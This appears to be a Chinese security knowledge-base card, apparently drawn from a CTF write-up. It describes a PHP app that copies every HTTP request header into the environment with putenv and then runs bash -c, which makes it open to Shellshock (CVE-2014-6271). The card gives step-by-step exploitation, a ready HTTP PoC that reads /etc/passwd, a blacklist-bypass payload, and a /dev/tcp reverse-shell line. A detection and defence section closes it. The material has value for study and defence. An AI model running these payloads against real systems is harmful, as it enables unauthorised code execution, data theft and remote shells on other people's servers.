---
id: web-php-rce-putenv-http-headers-shellshock-bash-c-whitelist-bypass
title: PHP 应用全量 putenv(HTTP_* 请求头) + system(bash -c) 触发 Shellshock：命令白名单对启动期注入无效，黑名单用非 :; 函数体绕过
type: scenario
domain: web
path: web/php/rce
technique: php-putenv-http-headers-shellshock-whitelist-bypass
tags:
- php
- shellshock
- cve-2014-6271
- bash
- putenv
- http-header
- whitelist-bypass
- waf-bypass
- rce
cve:
- CVE-2014-6271
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1448
  verified_at: '2026-12-21T01:56:49+08:00'
  notes: 已对照原文全文与图07（cmd.php 白名单 env/ls/ls -l/ls -al → execute($cmd)，cat flag → cat-flag.png 幌子）、图09/10（User-Agent 注入后 env 输出与 /etc/passwd 回显）核对：index.php 的 foreach($_SERVER) HTTP_* putenv、waf 黑名单 '\/flag' 与 ()\{:;\} 正则、execute() 的 system(sprintf('%s -c %s', $shell, escapeshellarg($cmd)))、() { return 1; } 函数体绕过黑名单、反引号 echo 回显、反弹 shell 均与原文一致；CVE-2014-6271 原文明确提及。无题名/平台域名/作者名；PoC 中 Host 用 target 占位。dedup 候选（同 CVE 的 webshell putenv+errorlog 卡、BASH_FUNC 卡等）触发与场景不同，非同一条链，保留。未本地复跑。
url: /docs/web/php/rce/web-php-rce-putenv-http-headers-shellshock-bash-c-whitelist-bypass/
draft: false
kb_aliases:
- HTTP 头 putenv 触发 Shellshock
- PHP putenv 全部 HTTP_ 请求头
- Shellshock 绕过 () { :; } 黑名单
- () { return 1; } Shellshock
- CVE-2014-6271 HTTP_USER_AGENT
- bash -c 命令白名单绕过
---

## 一句话结论

当 PHP 入口把 `$_SERVER` 中全部 `HTTP_*` 键（即任意请求头）用 `putenv("$key=$val")` 写进进程环境，随后又通过 `system("bash -c " . escapeshellarg($cmd))` 执行命令时，存在 Shellshock（CVE-2014-6271）的 bash 在启动瞬间就会导入形如函数定义的环境变量并执行其尾部命令——`$cmd` 的白名单只是"点火器"；若入口另有关键字黑名单拦 `() { :; };` 与 `/flag`，改用 `() { return 1; }` 函数体、并用命令替换把输出存进变量再 `echo`，即可绕过。

## 原理

- **Shellshock 根因（CVE-2014-6271）**：bash 启动为子进程初始化环境变量时对 `name=value` 调用 parse_and_execute；值以 `()` 开头会被当成函数定义导入，且旧版解析完函数定义后不截断，`}` 之后的内容继续当命令执行，所以 `HTTP_USER_AGENT=() { return 1;};<cmd>` 会在新 bash 启动时执行 `<cmd>`。
- **注入面一（应用层 putenv）**：入口源码 `foreach($_SERVER as $key => $val) { if (substr($key,0,5) === 'HTTP_') putenv("$key=$val"); }` 把任意请求头（`User-Agent` → `HTTP_USER_AGENT`、`Referer`、`Cookie` 等）变成 PHP 进程的环境变量；它不依赖 CGI/Apache 的头映射，是应用自己写入的。
- **注入面二（bash 子进程）**：`function execute($cmd, $shell='bash') { system(sprintf('%s -c %s', $shell, escapeshellarg($cmd))); }` —— 任何一次执行都会 fork/exec `bash -c '...'`，新 bash 继承上一段写入的环境变量并解析。
- **白名单为何失效**：白名单只校验进入 `execute()` 的 `$cmd`（如只允许 `env`、`ls`、`ls -l`、`ls -al`），恶意命令来自环境变量解析，不是 `$cmd` 的内容；选任一白名单命令（`env` 最合适）就能触发。
- **黑名单为何失效**：入口 `waf()` 对 `$_SERVER/$_GET/$_POST` 递归做 `preg_match`，黑名单为 `'\/flag'` 与 `'\(\)\s*\{\s*:;\s*\};'`（即标准的 `() { :; };`）。函数体换成 `return 1;` 就不匹配第二条正则：`() { return 1;};a=\`/bin/cat /etc/passwd\`;echo "a: $a"`。
- **输出回显**：注入命令的 stdout 直接进入 `system()` 的响应；用反引号命令替换把结果存进变量再 `echo` 便于阅读。被 `\/flag` 拦住的路径不放进 HTTP 请求：先拿到 shell，再在本地命令行直接引用。

## 触发条件

- PHP 应用把 `$_SERVER` 的 `HTTP_*` 值（或类似全量请求头）用 `putenv` 写入进程环境（常见于自写路由/框架的启动代码）。
- 之后应用会启动 `bash` 子进程：显式 `system('bash -c ...')`/`shell_exec`/`popen`，或 `/bin/sh` 指向 bash 的系统。
- 目标 bash 存在 Shellshock 漏洞（≤4.3 且未打补丁）。
- 攻击者可设置任意 HTTP 请求头；入口过滤没有覆盖 `()` 函数体的通用特征（原文只拦 `() { :; };`）。
- 响应能回显命令输出（`system` 直接输出）；无回显时需反弹/盲带外。

## 利用步骤

1. 确认功能页由 `include("$page.php")` 拼接（`?func=man` 对应 `man.php`），用 `php://filter/read=convert.base64-encode/resource=index` 读 `index.php` 源码（见关联卡）。
2. 从源码确认三点：`waf()` 的黑名单正则、全量 `HTTP_*` 的 `putenv` 循环、`execute()` 的 `bash -c` 调用。
3. 选定一个会被白名单放行的命令（如 `env`）作为触发请求的 `cmd`。
4. 在 `User-Agent` 请求头放入 `() { return 1;};a=\`/bin/cat /etc/passwd\`;echo "a: $a"`，请求该白名单命令。
5. 响应中出现 `/etc/passwd` 内容即 RCE 成功（执行者 web 用户）。
6. 换成反弹 shell 载荷获得交互 shell，再在本地引用被 HTTP 黑名单挡住的路径、运行 SUID 小工具等。

## PoC

```http
POST /index.php?func=cmd HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
User-Agent: () { return 1;};a=`/bin/cat /etc/passwd`;echo "a: $a"

cmd=env
```

说明：`cmd` 字段名以源码中的白名单变量为准；白名单放行的值有 `env`、`ls`、`ls -l`、`ls -al`（`cat flag` 只是返回一张图片的幌子分支）。上述请求的响应在 `env` 输出前后出现 `/etc/passwd` 内容。

```text
# 反弹 shell 时把注入段替换为：
() { return 1;};bash -i >& /dev/tcp/<ip>/<port> 0>&1
```

## 变体与关联

- **变体（黑名单绕过）**：函数体不用 `:;` 的写法都能过正则，如 `() { return 1; }`、`() { true; }`；头位置换成 `Referer`、`Cookie`、`X-Forwarded-For` 等（任何会映射为 `HTTP_*` 的头）。
- **输出回显变体**：`a=\`cmd\`;echo "$a"` 或 `a=$(cmd);echo "$a"`。
- **同类触发面**：CGI 由服务器自动把请求头映射为 `HTTP_*`，见 [[web-generic-rce-shellshock-cgi-user-agent-env-function]]；已获 PHP 代码执行时用 `putenv("PHP_LOL=() { x; }; cmd")` + `error_log`/`mail` 触发 bash、绕过 disable_functions，见 [[web-php-rce-disable-functions-shellshock-putenv-errorlog]]；补丁后仍可用 `BASH_FUNC_name%%` 导出函数，见 [[web-php-rce-putenv-bash-func-env-injection]]。
- **前置（读源码）**：[[web-php-file-inclusion-php-filter-base64-source-read]]。
- **后续**：拿到 shell 后若目标文件被"输出随机数→读回→memcmp"型 SUID 小工具保护，见 [[ctf-misc-random-challenge-self-redirect-stdout-stdin-same-file]]。

## 检测与防御

- **防御**：升级 bash 打 Shellshock 补丁；不要用 `putenv` 把任何请求头转发进进程环境（尤其禁止全量 `HTTP_*` 循环）；启动子进程前显式清环境（`env -i`/白名单环境变量）；避免通过 shell 执行（改用 `proc_open` 参数数组而非 `bash -c`）。
- **WAF 规则**：不要只匹配固定 `() { :; };` 串；对 `HTTP_*` 值匹配 `\(\s*\)\s*\{`、`};` 等函数定义特征，命中即拒绝。
- **检测**：请求头/`$_SERVER` 出现 `() {`、反引号、`/etc/passwd`、`/dev/tcp`；web 用户进程树里出现 `bash -c env` 之类白名单命令；响应中出现 `/etc/passwd` 或 `HTTP_HOST=`（`env` 输出）等异常回显。
